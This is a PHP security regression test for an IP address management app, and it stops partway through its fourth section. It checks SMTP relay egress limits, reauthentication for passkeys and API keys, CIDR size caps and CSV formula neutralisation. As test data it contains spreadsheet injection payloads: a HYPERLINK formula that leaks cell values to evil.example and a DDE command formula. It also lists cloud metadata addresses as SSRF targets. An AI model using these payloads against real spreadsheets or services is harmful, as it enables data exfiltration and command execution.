<?php

declare(strict_types=1);

/*
 * Regression checks for the ZOR-1104 security sweep (ROX-116, ROX-117), one section per finding,
 * against the real app on `php -S` (TENANT_GUARD enforcing), tests/stubs/smtp-sink.php and a fresh
 * database. Every section fails on 74330f3 and passes once its fix is in:
 *
 *   1  an organisation's SMTP relay cannot point at loopback, private, link-local or metadata
 *      addresses or a non-mail port (also when stored before the check existed); refused, closed,
 *      silent and non-SMTP ports give one and the same answer; failures pause the relay, so
 *      verification mail cannot be used as an unlimited port probe
 *   2  adding a passkey, setting up an authenticator app and creating an API key need the current
 *      password; a session alone cannot plant a passkey that survives a password change (Chromium,
 *      virtual authenticator)
 *   3  a CIDR above MAX_SUBNET_HOSTS is refused before anything is allocated or stored (subnets,
 *      scans, multi-node fan-out, the worker), with bounded memory; normal ranges still work
 *   4  every cell of every CSV export is quoted and neutralised (audit, history, subnet, full)
 *   5  sign-in throttles count an IPv6 client by its /64
 *   6  verification mail is capped per organisation and per recipient address, and audited
 *   7  an unknown username takes as long to refuse as a known one
 *   8  the real process environment beats .env under php -S, the CLI and PHP-FPM (APP_DEBUG,
 *      TENANT_GUARD, HYPERVISOR_ALLOW_LOOPBACK, display_errors, DB_*), and .env still fills gaps
 *   9  the data-href and alert-link path check refuses backslashes and control characters
 *
 *   scripts/check-security-sweep.sh   (throwaway MariaDB in Docker, MARIADB_IMAGE)
 *   php tests/security-sweep.php      (DB_* must point at a missing or empty database)
 *
 * SWEEP_NO_BROWSER=1 skips the Chromium passkey check (loudly). Exit status 0 when every check passes.
 */

$root = dirname(__DIR__);
const PASSWORD = 'sweep-check-pass-1';
$appEnv = ['TENANT_GUARD' => 'enforce', 'DEPLOY_SECRET_KEY' => base64_encode(random_bytes(32)), 'APP_KEY' => base64_encode(random_bytes(32)), 'MAIL_TIMEOUT' => '3', 'TRUSTED_PROXIES' => '127.0.0.1,::1'];
foreach ($appEnv as $k => $v) {
    putenv("{$k}={$v}");
    $_ENV[$k] = $v;
}
require $root . '/bootstrap.php';

use App\Mail\SmtpConfig;
use App\Support\Auth;
use App\Support\Database;
use App\Support\Tenant;
use App\Support\Tenants;
use App\Support\Totp;
use App\Support\Uuid;

$failures = [];
$checks = 0;
$ok = static function (bool $cond, string $msg) use (&$failures, &$checks): bool {
    $checks++;
    if (!$cond) {
        $failures[] = $msg;
        fwrite(STDOUT, "  FAIL {$msg}\n");
    }
    return $cond;
};
$step = static fn (string $s) => fwrite(STDOUT, "== {$s}\n");
$section = static function (string $name, callable $fn) use ($step, $ok): void {
    $step($name);
    try {
        $fn();
    } catch (\Throwable $e) {
        $ok(false, "{$name}: crashed: " . get_class($e) . ': ' . $e->getMessage() . ' at ' . basename($e->getFile()) . ':' . $e->getLine());
    }
};

$dbName = (string) env('DB_DATABASE', 'roxy_ipam');
$pdo = new PDO(
    sprintf('mysql:host=%s;port=%s;charset=utf8mb4', (string) env('DB_HOST', '127.0.0.1'), (string) env('DB_PORT', '3306')),
    (string) env('DB_USERNAME', 'root'),
    (string) env('DB_PASSWORD', ''),
    [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION, PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC]
);
$existing = (int) $pdo->query('SELECT COUNT(*) FROM information_schema.TABLES WHERE TABLE_SCHEMA = ' . $pdo->quote($dbName))->fetchColumn();
if ($existing > 0) {
    fwrite(STDERR, "Refusing to run: database `{$dbName}` already has {$existing} tables. Point DB_DATABASE at a missing or empty database.\n");
    exit(1);
}
$q = static function (string $sql, array $params = []) use ($pdo, $dbName): PDOStatement {
    $pdo->exec('USE `' . $dbName . '`');
    $st = $pdo->prepare($sql);
    $st->execute($params);
    return $st;
};
$dbEnv = ['DB_HOST' => (string) env('DB_HOST', '127.0.0.1'), 'DB_PORT' => (string) env('DB_PORT', '3306'), 'DB_DATABASE' => $dbName, 'DB_USERNAME' => (string) env('DB_USERNAME', 'root'), 'DB_PASSWORD' => (string) env('DB_PASSWORD', '')];
/** Runs PHP with exactly $env (plus PATH): [exit code, output]. */
$php = static function (array $args, array $env, ?string $stdin = null, ?string $cwd = null) use ($root): array {
    $proc = proc_open(array_merge([PHP_BINARY], $args), [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pipes, $cwd ?? $root, $env + ['PATH' => (string) getenv('PATH')]);
    fwrite($pipes[0], (string) $stdin);
    fclose($pipes[0]);
    $out = stream_get_contents($pipes[1]) . stream_get_contents($pipes[2]);
    return [proc_close($proc), $out];
};
$tmp = sys_get_temp_dir() . '/roxipam-sweep-' . getmypid();
@mkdir($tmp);
$procs = [];
register_shutdown_function(static function () use (&$procs, $tmp): void {
    foreach ($procs as $p) {
        if (is_resource($p)) {
            $st = proc_get_status($p);
            if ($st['running']) {
                posix_kill($st['pid'], SIGTERM);
            }
            proc_terminate($p);
        }
    }
    exec('rm -rf ' . escapeshellarg($tmp));
});
$freePort = static function (): int {
    $s = stream_socket_server('tcp://127.0.0.1:0');
    $p = (int) substr((string) strrchr((string) stream_socket_get_name($s, false), ':'), 1);
    fclose($s);
    return $p;
};
$waitPort = static function (int $port): void {
    for ($i = 0; $i < 100 && !@fsockopen('127.0.0.1', $port); $i++) {
        usleep(100_000);
    }
};
$resetThrottle = static fn () => $q('DELETE FROM auth_throttle');

// ---------------------------------------------------------------------------------------------
$step('Install: migrate, super-admin (tenant A), tenant B, users, Main SMTP to a local sink');
[$code, $out] = $php(['database/migrate.php'], $appEnv + $dbEnv);
$ok($code === 0, "migrate.php exited {$code}: " . trim(substr($out, -300))) || exit(1);
[$code, $out] = $php(['bin/create-admin.php', 'sweep-admin'], $appEnv + $dbEnv, PASSWORD . "\n");
$ok($code === 0, "create-admin exited {$code}: " . trim($out)) || exit(1);
$tA = (int) $q('SELECT id FROM tenants ORDER BY id LIMIT 1')->fetchColumn();
$tB = Tenant::system(static fn () => Tenants::create('Tenant B', false, false));
Tenant::run($tB, static fn () => Tenants::seed());
Tenant::system(static fn () => Database::run('INSERT INTO domains (tenant_id, domain, is_primary) VALUES (?, ?, 1)', [$tB, 'b.example.net']));
$q('UPDATE tenants SET scan_any_target = 1 WHERE id = ?', [$tA]);
$hash = password_hash(PASSWORD, PASSWORD_BCRYPT);
$addUser = static fn (int $t, string $name, string $role) => (int) Tenant::run($t, static fn () => Database::run(
    'INSERT INTO users (uuid, tenant_id, username, password_hash, role) VALUES (?, @tenant, ?, ?, ?)', [Uuid::v4(), $name, $hash, $role]
)->lastInsertRowid);
$alice = $addUser($tA, 'alice', 'operator');
$addUser($tB, 'badmin', 'admin');
$addUser($tB, 'bob', 'viewer');

$mainSink = "{$tmp}/main-sink";
$spoofSink = "{$tmp}/spoof-sink";
$mainSinkPort = $freePort();
$spoofSinkPort = $freePort();
foreach ([[$mainSink, $mainSinkPort], [$spoofSink, $spoofSinkPort]] as [$dir, $p]) {
    $procs[] = proc_open([PHP_BINARY, 'tests/stubs/smtp-sink.php', "--listen=127.0.0.1:{$p}", "--dir={$dir}", '--mode=plain'],
        [0 => ['file', '/dev/null', 'r'], 1 => ['file', "{$tmp}/sinks.log", 'a'], 2 => ['file', "{$tmp}/sinks.log", 'a']], $pp, $root);
    $waitPort($p);
}
$mails = static fn (string $dir) => count(glob("{$dir}/msg-*.eml") ?: []);
Tenant::system(static fn () => SmtpConfig::save(['host' => '127.0.0.1', 'port' => $mainSinkPort, 'encryption' => 'none', 'verify_tls' => false, 'username' => '', 'from_address' => 'noreply@example.com', 'from_name' => 'ROXIPAM'], SmtpConfig::MAIN));

// Two app servers on the same database: the default policy, and one whose operator allows
// loopback relays on any port (TENANT_SMTP_ALLOWED_NETWORKS / _PORTS) to see what a reachable
// local port answers.
$servers = [];
foreach (['main' => [], 'exempt' => ['TENANT_SMTP_ALLOWED_NETWORKS' => '127.0.0.0/8', 'TENANT_SMTP_ALLOWED_PORTS' => '*']] as $label => $extra) {
    $port = $freePort();
    $procs[] = proc_open([PHP_BINARY, '-d', 'memory_limit=128M', '-S', "127.0.0.1:{$port}", '-t', 'public', 'public/index.php'],
        [0 => ['file', '/dev/null', 'r'], 1 => ['file', "{$tmp}/app-{$label}.log", 'a'], 2 => ['file', "{$tmp}/app-{$label}.log", 'a']], $pa, $root,
        $extra + $appEnv + $dbEnv + ['PHP_CLI_SERVER_WORKERS' => '4', 'PATH' => (string) getenv('PATH')]);
    $waitPort($port);
    $servers[$label] = $port;
}
$base = "http://127.0.0.1:{$servers['main']}";
$baseX = "http://127.0.0.1:{$servers['exempt']}";

/** One browser or API client: its own cookie, a base URL and fixed extra headers. */
$client = static function (string $base, array $headers = []): object {
    return new class ($base, $headers) {
        public ?string $cookie = null;
        public function __construct(public string $base, public array $headers)
        {
        }
        public function req(string $method, string $path, mixed $body = null, array $extra = []): array
        {
            $h = array_merge($this->headers, $extra, ['X-Requested-With: XMLHttpRequest']);
            if ($this->cookie !== null) {
                $h[] = 'Cookie: ' . $this->cookie;
            }
            $content = null;
            if ($body !== null) {
                $h[] = 'Content-Type: application/json';
                $content = json_encode($body);
            }
            $started = microtime(true);
            $resp = @file_get_contents($this->base . $path, false, stream_context_create(['http' => [
                'method' => $method, 'header' => implode("\r\n", $h), 'content' => $content, 'ignore_errors' => true, 'timeout' => 120, 'follow_location' => 0,
            ]]));
            $status = 0;
            foreach ($http_response_header ?? [] as $line) {
                if (preg_match('#^HTTP/\S+\s+(\d{3})#', $line, $m)) {
                    $status = (int) $m[1];
                } elseif (preg_match('/^set-cookie:\s*([^=;]+=[^;]+)/i', $line, $m)) {
                    $this->cookie = $m[1];
                }
            }
            return ['status' => $status, 'json' => json_decode((string) $resp, true), 'body' => (string) $resp, 'secs' => microtime(true) - $started];
        }
        public function login(string $user, string $password = PASSWORD, array $extra = []): array
        {
            return $this->req('POST', '/api/auth/login', ['username' => $user, 'password' => $password], $extra);
        }
    };
};
$signedIn = static function (string $base, string $user, array $headers = []) use ($client, $ok): object {
    $c = $client($base, $headers);
    $r = $c->login($user);
    $ok($r['status'] === 200, "{$user} signs in on {$base} ({$r['status']}): " . substr($r['body'], 0, 200));
    return $c;
};
$hostB = ['Host: b.example.net'];

// ---------------------------------------------------------------------------------------------
$section('1. An organisation\'s SMTP relay: egress policy, one answer for every unreachable port, a pause after failures', static function () use ($ok, $q, $tB, $signedIn, $base, $baseX, $hostB, $spoofSink, $spoofSinkPort, $mails, $resetThrottle, $freePort, $waitPort, $tmp, &$procs, $root): void {
    $tq = static fn () => (int) $q("SELECT COUNT(*) FROM tenant_settings WHERE tenant_id = ? AND `key` LIKE 'tenant\\_smtp\\_%'", [$tB])->fetchColumn();
    $b = $signedIn($base, 'badmin', $hostB);
    $form = ['encryption' => 'none', 'verify_tls' => false, 'from_address' => 'security@example.com', 'from_name' => 'ROXIPAM Security'];
    foreach ([['127.0.0.1', 2525], ['localhost', 587], ['::1', 587], ['::ffff:127.0.0.1', 587], ['10.0.0.5', 587], ['192.168.1.10', 25], ['100.100.100.200', 587], ['169.254.169.254', 587], ['metadata.google.internal', 587], ['fd00::25', 587], ['192.0.2.10', 22], ['192.0.2.10', 3306]] as [$host, $port]) {
        $r = $b->req('PUT', '/api/settings/mail', ['host' => $host, 'port' => $port] + $form);
        $ok($r['status'] === 400 && $tq() === 0, "a tenant admin cannot point the relay at {$host}:{$port} ({$r['status']}): " . substr($r['body'], 0, 220));
    }
    $r = $b->req('PUT', '/api/settings/mail', ['host' => '192.0.2.10', 'port' => 587] + $form);
    $ok($r['status'] === 200 && $tq() === 8, 'a public address on a mail port is still accepted: ' . substr($r['body'], 0, 200));
    $b->req('DELETE', '/api/settings/mail');

    // A relay stored before the policy existed (or written behind the API) is refused at send time.
    $legacy = ['host' => '127.0.0.1', 'port' => (string) $spoofSinkPort, 'encryption' => 'none', 'verify_tls' => 'false', 'username' => '', 'password' => '', 'from_address' => 'security@example.com', 'from_name' => 'ROXIPAM Security'];
    foreach ($legacy as $k => $v) {
        $q('INSERT INTO tenant_settings (tenant_id, `key`, value) VALUES (?, ?, ?) ON DUPLICATE KEY UPDATE value = VALUES(value)', [$tB, 'tenant_smtp_' . $k, $v]);
    }
    $resetThrottle();
    $r = $b->req('POST', '/api/settings/mail/test', ['to' => 'owner@example.com']);
    $ok($r['status'] === 409 && ($r['json']['category'] ?? '') === 'config' && $mails($spoofSink) === 0, "a stored loopback relay is refused at send time and nothing reaches the local MTA ({$r['status']}, " . $mails($spoofSink) . ' mails): ' . substr($r['body'], 0, 200));
    for ($i = 1; $i <= 3; $i++) {
        $b->req('POST', '/api/users', ['username' => "legacy-relay-{$i}", 'password' => 'secret-pass-1', 'role' => 'viewer', 'email' => "victim{$i}@example.net"]);
    }
    $ok($mails($spoofSink) === 0, 'verification mail of new users never reaches the loopback relay either (' . $mails($spoofSink) . ' mails)');
    $q("DELETE FROM tenant_settings WHERE tenant_id = ? AND `key` LIKE 'tenant\\_smtp\\_%'", [$tB]);

    // Ports on the panel host, where an operator allows loopback relays.
    $closed = $freePort();
    $silent = $freePort();
    $closing = $freePort();
    $count = "{$tmp}/closing-accepts";
    file_put_contents($count, '');
    $procs[] = proc_open([PHP_BINARY, '-r', '$s = stream_socket_server("tcp://127.0.0.1:' . $silent . '"); $held = []; while (true) { $c = @stream_socket_accept($s, 3600); if ($c) { $held[] = $c; } }'],
        [0 => ['file', '/dev/null', 'r'], 1 => ['file', '/dev/null', 'a'], 2 => ['file', '/dev/null', 'a']], $p1, $root);
    $procs[] = proc_open([PHP_BINARY, '-r', '$s = stream_socket_server("tcp://127.0.0.1:' . $closing . '"); while (true) { $c = @stream_socket_accept($s, 3600); if ($c) { file_put_contents(' . var_export($count, true) . ', ".", FILE_APPEND); fwrite($c, "SSH-2.0-OpenSSH_9.7\r\n"); fclose($c); } }'],
        [0 => ['file', '/dev/null', 'r'], 1 => ['file', '/dev/null', 'a'], 2 => ['file', '/dev/null', 'a']], $p2, $root);
    $waitPort($silent);
    $waitPort($closing);
    file_put_contents($count, '');
    $x = $signedIn($baseX, 'badmin', $hostB);
    $answers = [];
    foreach (['closed' => $closed, 'silent' => $silent, 'not SMTP' => $closing] as $label => $port) {
        $resetThrottle();
        $r = $x->req('PUT', '/api/settings/mail', ['host' => '127.0.0.1', 'port' => $port] + $form);
        $ok($r['status'] === 200, "with TENANT_SMTP_ALLOWED_NETWORKS the loopback relay on the {$label} port saves ({$r['status']}): " . substr($r['body'], 0, 160));
        $r = $x->req('POST', '/api/settings/mail/test', ['to' => 'owner@example.com']);
        $answers[$label] = [$r['status'], $r['json']['category'] ?? null, str_replace((string) $port, 'PORT', (string) ($r['json']['error'] ?? $r['body']))];
    }
    $ok(count(array_unique(array_map('json_encode', $answers))) === 1, 'a closed, a silent and a non-SMTP port get the same answer (no port oracle): ' . json_encode($answers));
    $audit = $q("SELECT details FROM audit_log WHERE tenant_id = ? AND action = 'settings_mail.test' ORDER BY id DESC LIMIT 3", [$tB])->fetchAll(PDO::FETCH_COLUMN);
    $ok(count($audit) === 3 && count(array_unique(array_map(static fn ($d) => preg_replace('/127\.0\.0\.1:\d+/', 'ADDR', (string) (json_decode((string) $d, true)['error'] ?? '')), $audit))) === 1, 'the audit log, which the tenant reads, holds the same text for all three: ' . implode(' | ', $audit));

    // Each verification mail connects to the relay: failures pause it instead of probing forever.
    $resetThrottle();
    $x->req('PUT', '/api/settings/mail', ['host' => '127.0.0.1', 'port' => $closing] + $form);
    file_put_contents($count, '');
    for ($i = 1; $i <= 14; $i++) {
        $x->req('POST', '/api/users', ['username' => "probe-{$i}", 'password' => 'secret-pass-1', 'role' => 'viewer', 'email' => "probe{$i}@example.net"]);
    }
    clearstatcache();
    $accepts = strlen((string) file_get_contents($count));
    $ok($accepts <= 10, "14 users with an address made at most 10 connections to a failing relay ({$accepts})");
    $r = $x->req('POST', '/api/settings/mail/test', ['to' => 'owner@example.com']);
    $ok(str_contains((string) ($r['json']['error'] ?? ''), 'paused'), 'after repeated failures the relay is paused: ' . substr($r['body'], 0, 200));
    $q("DELETE FROM tenant_settings WHERE tenant_id = ? AND `key` LIKE 'tenant\\_smtp\\_%'", [$tB]);
    $resetThrottle();
});

// ---------------------------------------------------------------------------------------------
$section('2. Passkeys, authenticator apps and API keys need the current password', static function () use ($ok, $q, $client, $signedIn, $base, $hostB, $alice, $resetThrottle, $root, $tmp, $hash): void {
    $resetThrottle();
    $a = $signedIn($base, 'alice');
    $r = $a->req('POST', '/api/auth/totp/setup', []);
    $ok($r['status'] === 403 && !isset($r['json']['secret']), "TOTP setup with a session alone is refused ({$r['status']})");
    $r = $a->req('POST', '/api/auth/totp/setup', ['password' => 'wrong-password']);
    $ok($r['status'] === 403, "TOTP setup with a wrong password is refused ({$r['status']})");
    $ok((int) $q("SELECT COUNT(*) FROM audit_log WHERE action = 'auth.reauth_failed' AND user_id = ?", [$alice])->fetchColumn() >= 1, 'the wrong password is audited');
    $resetThrottle();
    $r = $a->req('POST', '/api/auth/totp/setup', ['password' => PASSWORD]);
    $secret = str_replace(' ', '', (string) ($r['json']['secret'] ?? ''));
    $ok($r['status'] === 200 && $secret !== '', "with the password, setup starts ({$r['status']})");
    $hijack = $signedIn($base, 'alice');
    $code = Totp::code($secret, Totp::step());
    $r = $hijack->req('POST', '/api/auth/totp/enable', ['code' => $code]);
    $ok($r['status'] === 403 && (int) $q('SELECT COUNT(*) FROM user_totp WHERE user_id = ? AND enabled_at IS NOT NULL', [$alice])->fetchColumn() === 0, "another session cannot finish a setup it did not confirm ({$r['status']})");
    $r = $a->req('POST', '/api/auth/totp/enable', ['code' => $code]);
    $ok($r['status'] === 200 && count($r['json']['recovery_codes'] ?? []) > 0, "the session that gave the password finishes it ({$r['status']})");
    $q('DELETE FROM user_totp WHERE user_id = ?', [$alice]);
    $q('DELETE FROM user_recovery_codes WHERE user_id = ?', [$alice]);

    $local = $signedIn(str_replace('127.0.0.1', 'localhost', $base), 'alice');
    $r = $local->req('POST', '/api/auth/passkeys/options', []);
    $ok($r['status'] === 403 && !isset($r['json']['publicKey']), "passkey creation options with a session alone are refused ({$r['status']})");
    $r = $local->req('POST', '/api/auth/passkeys', ['name' => 'planted', 'id' => 'AAAA', 'clientDataJSON' => 'AAAA', 'attestationObject' => 'AAAA']);
    $ok($r['status'] === 403, "registering a passkey without a fresh password is refused before the attestation is read ({$r['status']})");
    $r = $local->req('POST', '/api/auth/passkeys/options', ['password' => PASSWORD]);
    $ok($r['status'] === 200 && isset($r['json']['publicKey']['challenge']), "with the password the options come ({$r['status']})");

    $resetThrottle();
    $b = $signedIn($base, 'badmin', $hostB);
    $keys = static fn () => (int) $q('SELECT COUNT(*) FROM api_keys')->fetchColumn();
    $r = $b->req('POST', '/api/apikeys', ['name' => 'planted']);
    $ok($r['status'] === 403 && $keys() === 0, "an API key with a session alone is refused ({$r['status']})");
    $r = $b->req('POST', '/api/apikeys', ['name' => 'planted', 'password' => 'wrong-password']);
    $ok($r['status'] === 403 && $keys() === 0, "an API key with a wrong password is refused ({$r['status']})");
    $resetThrottle();
    $r = $b->req('POST', '/api/apikeys', ['name' => 'mine', 'password' => PASSWORD]);
    $ok($r['status'] === 201 && str_starts_with((string) ($r['json']['key'] ?? ''), 'roxy_'), "with the password the key is made ({$r['status']})");
    $k = $client($base, array_merge($hostB, ['X-Api-Key: ' . ($r['json']['key'] ?? '')]));
    $r = $k->req('POST', '/api/apikeys', ['name' => 'second']);
    $ok($r['status'] === 403 && $keys() === 1, "an API key alone cannot mint another key ({$r['status']})");

    // The ROX-117 scenario in Chromium: with only alice's session, plant a passkey, let her change
    // her password, then sign in with the passkey.
    if (getenv('SWEEP_NO_BROWSER') === '1') {
        fwrite(STDERR, "Passkey browser check SKIPPED (SWEEP_NO_BROWSER=1)\n");
        return;
    }
    $resetThrottle();
    $q('DELETE FROM webauthn_credentials');
    $out = shell_exec('NODE_PATH=' . escapeshellarg($root . '/scripts/docs/node_modules') . ' node ' . escapeshellarg($root . '/tests/security-sweep-passkey.mjs') . ' ' . escapeshellarg(str_replace('127.0.0.1', 'localhost', $base)) . ' alice ' . escapeshellarg(PASSWORD) . ' 2>&1');
    $res = json_decode((string) (preg_match('/^RESULT (.*)$/m', (string) $out, $m) ? $m[1] : ''), true);
    $ok(is_array($res), 'the passkey browser check ran: ' . substr((string) $out, -600));
    if (is_array($res)) {
        $ok(str_starts_with((string) $res['attacker'], 'error'), 'Passkeys.register() with only the session fails: ' . $res['attacker']);
        $ok($res['planted'] === 0, "no passkey reached the authenticator ({$res['planted']})");
        $ok($res['after_password_change'] !== 'alice', 'after the password change no planted passkey signs in: ' . $res['after_password_change']);
        $ok($res['legit'] === 'ok' && $res['legit_signin'] === 'alice', "with the password a passkey is added and signs in: {$res['legit']} / {$res['legit_signin']}");
    }
    $q('UPDATE users SET password_hash = ? WHERE id = ?', [$hash, $alice]);
    $q('DELETE FROM webauthn_credentials');
    $resetThrottle();
});

// ---------------------------------------------------------------------------------------------
$section('3. CIDR size cap (MAX_SUBNET_HOSTS) before anything is allocated', static function () use ($ok, $q, $tA, $signedIn, $base, $php, $appEnv, $dbEnv): void {
    $s = $signedIn($base, 'sweep-admin');
    $subnets = static fn (string $cidr) => (int) $q('SELECT COUNT(*) FROM subnets WHERE cidr = ?', [$cidr])->fetchColumn();
    foreach (['10.0.0.0/8', '0.0.0.0/0', '10.0.0.0/15'] as $cidr) {
        $r = $s->req('POST', '/api/subnets', ['name' => 'too big ' . $cidr, 'cidr' => $cidr]);
        $ok($r['status'] === 400 && str_contains((string) ($r['json']['error'] ?? ''), 'MAX_SUBNET_HOSTS') && $subnets($cidr) === 0, "subnet {$cidr}: a clear 400 and no row ({$r['status']}, rows " . $subnets($cidr) . '): ' . substr($r['body'], 0, 200));
    }
    $r = $s->req('POST', '/api/subnets', ['name' => 'doc net', 'cidr' => '192.0.2.0/24']);
    $ok($r['status'] === 201 && (int) $q('SELECT COUNT(*) FROM ip_addresses WHERE subnet_id = ?', [$r['json']['id'] ?? 0])->fetchColumn() === 254, "a /24 still makes 254 addresses ({$r['status']})");
    $r = $s->req('POST', '/api/subnets', ['name' => 'big lab', 'cidr' => '10.20.0.0/16']);
    $ok($r['status'] === 201 && (int) $q('SELECT COUNT(*) FROM ip_addresses WHERE subnet_id = ?', [$r['json']['id'] ?? 0])->fetchColumn() === 65534, sprintf('a /16 (the default limit) still makes 65,534 addresses (%d, %.1f s)', $r['status'], $r['secs']));
    $q('DELETE FROM subnets WHERE cidr = ?', ['10.20.0.0/16']);
    $r = $s->req('POST', '/api/scans', ['target' => '10.0.0.0/8', 'scan_type' => 'quick']);
    $ok($r['status'] === 400 && str_contains((string) ($r['json']['error'] ?? ''), 'MAX_SUBNET_HOSTS') && (int) $q("SELECT COUNT(*) FROM scan_jobs WHERE target = '10.0.0.0/8'")->fetchColumn() === 0, "a scan of a /8 is refused before a job exists ({$r['status']})");

    // A subnet above the limit that already exists (made before the cap, or after MAX_SUBNET_HOSTS
    // was lowered) is skipped by the scheduler; the subnets after it are still scheduled.
    $remote = (int) Tenant::run($tA, static fn () => Database::run(
        "INSERT INTO scanner_nodes (tenant_id, name, is_local, token_hash, enabled, last_heartbeat_at) VALUES (@tenant, 'remote-sweep', 0, ?, 1, UTC_TIMESTAMP())",
        [str_repeat('a', 64)]
    )->lastInsertRowid);
    $q("INSERT INTO subnets (tenant_id, name, cidr, auto_scan_nodes) VALUES (?, 'legacy huge', '10.30.0.0/15', ?)", [$tA, json_encode([$remote])]);
    $q("INSERT INTO subnets (tenant_id, name, cidr) VALUES (?, 'after the huge one', '198.51.100.0/24')", [$tA]);
    foreach (['auto_scan_enabled' => 'true', 'auto_scan_interval' => '1h'] as $k => $v) {
        $q('INSERT INTO tenant_settings (tenant_id, `key`, value) VALUES (?, ?, ?) ON DUPLICATE KEY UPDATE value = VALUES(value)', [$tA, $k, $v]);
    }
    [$code, $out] = $php(['bin/worker.php', '--once'], ['NMAP_PATH' => '/bin/false', 'PING_PATH' => '/bin/false'] + $appEnv + $dbEnv);
    $jobs = static fn (string $t) => (int) $q('SELECT COUNT(*) FROM scan_jobs WHERE target = ?', [$t])->fetchColumn();
    $ok($jobs('10.30.0.0/15') === 0 && $jobs('198.51.100.0/24') === 1 && str_contains($out, 'MAX_SUBNET_HOSTS'), 'the scheduler skips an existing subnet above the limit, says why, and still schedules the next one (exit ' . $code . '): ' . substr(trim($out), -400));
    $q("UPDATE tenant_settings SET value = 'false' WHERE tenant_id = ? AND `key` = 'auto_scan_enabled'", [$tA]);
    $q("DELETE FROM subnets WHERE cidr IN ('10.30.0.0/15', '198.51.100.0/24')");
    $q('DELETE FROM scanner_nodes WHERE id = ?', [$remote]);

    $probe = <<<'PHP'
        require 'bootstrap.php';
        use App\Support\IpUtils;
        use App\Support\Tenant;
        $out = [];
        try { IpUtils::expandCidr('10.0.0.0/8'); $out['expand'] = 'expanded'; } catch (LengthException $e) { $out['expand'] = 'refused'; }
        try { iterator_count(IpUtils::hosts('0.0.0.0/0')); $out['hosts0'] = 'expanded'; } catch (LengthException $e) { $out['hosts0'] = 'refused'; }
        try { Tenant::run((int) $argv[1], static fn () => App\Scanner\Scanner::resolveTarget('10.0.0.0/8')); $out['resolve'] = 'expanded'; } catch (LengthException $e) { $out['resolve'] = 'refused'; }
        try { Tenant::run((int) $argv[1], static fn () => App\Scanner\FanOut::createJob('10.0.0.0/8', 'quick', null, [App\Scanner\FanOut::localNodeId()], null)); $out['fanout'] = 'created'; } catch (InvalidArgumentException $e) { $out['fanout'] = str_contains($e->getMessage(), 'MAX_SUBNET_HOSTS') ? 'refused' : $e->getMessage(); }
        $out['peak_mb'] = round(memory_get_peak_usage() / 1048576, 1);
        $out['n24'] = count(IpUtils::expandCidr('192.0.2.0/24'));
        try { $out['n23'] = count(IpUtils::expandCidr('192.0.2.0/23')); } catch (LengthException $e) { $out['n23'] = 'refused'; }
        echo 'RESULT ' . json_encode($out);
        PHP;
    [$code, $out] = $php(['-d', 'memory_limit=64M', '-r', $probe, (string) $tA], $appEnv + $dbEnv);
    $res = json_decode(preg_match('/RESULT (.*)$/m', $out, $m) ? $m[1] : 'null', true);
    $ok($code === 0 && is_array($res) && $res['expand'] === 'refused' && $res['hosts0'] === 'refused' && $res['resolve'] === 'refused' && $res['fanout'] === 'refused' && $res['peak_mb'] < 16,
        "expandCidr, hosts, resolveTarget (worker scans) and FanOut::createJob refuse a /8 under 64 MB without allocating (exit {$code}): " . substr($out, -300));
    $ok(is_array($res) && $res['n24'] === 254 && $res['n23'] === 510, 'with the default limit a /23 still expands');
    [$code, $out] = $php(['-r', $probe, (string) $tA], ['MAX_SUBNET_HOSTS' => '300'] + $appEnv + $dbEnv);
    $res = json_decode(preg_match('/RESULT (.*)$/m', $out, $m) ? $m[1] : 'null', true);
    $ok(is_array($res) && $res['n24'] === 254 && $res['n23'] === 'refused', 'MAX_SUBNET_HOSTS=300 allows a /24 and refuses a /23: ' . substr($out, -200));
});

// ---------------------------------------------------------------------------------------------
$section('4. CSV exports: one writer, every cell quoted and neutralised', static function () use ($ok, $q, $tA, $client, $signedIn, $base, $resetThrottle): void {
    $leak = '=HYPERLINK("https://evil.example/?leak="&A2&B2,"Click for details")';
    $r = $client($base)->login($leak, 'whatever');
    $ok($r['status'] === 401, "the formula username is refused at sign-in ({$r['status']})");
    $resetThrottle();
    $s = $signedIn($base, 'sweep-admin');
    $subnetId = (int) $q("SELECT id FROM subnets WHERE cidr = '192.0.2.0/24'")->fetchColumn();
    $ipId = (int) $q("SELECT id FROM ip_addresses WHERE subnet_id = ? AND ip = '192.0.2.20'", [$subnetId])->fetchColumn();
    $r = $s->req('POST', '/api/users', ['username' => '=HYPERLINK("http://evil.example/cb")', 'password' => PASSWORD, 'role' => 'operator']);
    $ok($r['status'] === 201, "an operator with a formula username ({$r['status']}): " . substr($r['body'], 0, 200));
    $op = $signedIn($base, '=HYPERLINK("http://evil.example/cb")');
    $r = $op->req('PUT', "/api/ips/{$ipId}", ['hostname' => 'web",=HYPERLINK("https://evil.example/"&C3),"x', 'notes' => "=cmd|' /C calc'!A0", 'os' => '=HYPERLINK("http://evil.example/os")', 'status' => 'in_use']);
    $ok($r['status'] === 200, "the operator writes hostile hostname, notes and OS ({$r['status']}): " . substr($r['body'], 0, 160));
    $r = $s->req('POST', '/api/subnets', ['name' => '@SUM(1+1)', 'cidr' => 'custom:=HYPERLINK("http://x")']);
    $ok($r['status'] === 201, "a custom pool with a formula name ({$r['status']})");

    foreach (['/api/audit/export?format=csv&days=1', '/api/history/export?format=csv&days=1', "/api/export/subnet/{$subnetId}?format=csv", "/api/history/export/subnet/{$subnetId}?format=csv", '/api/export/all?format=csv', '/api/history/export/all?format=csv'] as $path) {
        $r = $s->req('GET', $path);
        $lines = array_values(array_filter(explode("\n", $r['body']), static fn ($l) => $l !== ''));
        $width = count(str_getcsv($lines[0] ?? '', ',', '"', ''));
        $bad = [];
        foreach (array_slice($lines, 1) as $i => $line) {
            $cells = str_getcsv($line, ',', '"', '');
            if (count($cells) !== $width) {
                $bad[] = 'row ' . ($i + 1) . ' has ' . count($cells) . " cells, not {$width}";
            }
            if (!str_starts_with($line, '"')) {
                $bad[] = 'row ' . ($i + 1) . ' starts unquoted';
            }
            foreach ($cells as $c) {
                if ($c !== '' && in_array($c[0], ['=', '+', '-', '@', "\t", "\r"], true) && !preg_match('/^-?\d+(\.\d+)?$/', $c)) {
                    $bad[] = 'formula cell ' . substr($c, 0, 60);
                }
            }
        }
        $ok($r['status'] === 200 && count($lines) > 1 && $bad === [], "{$path}: " . (count($lines) - 1) . ' rows, every cell quoted, none read as a formula' . ($bad ? ': ' . implode('; ', array_slice($bad, 0, 4)) : ''));
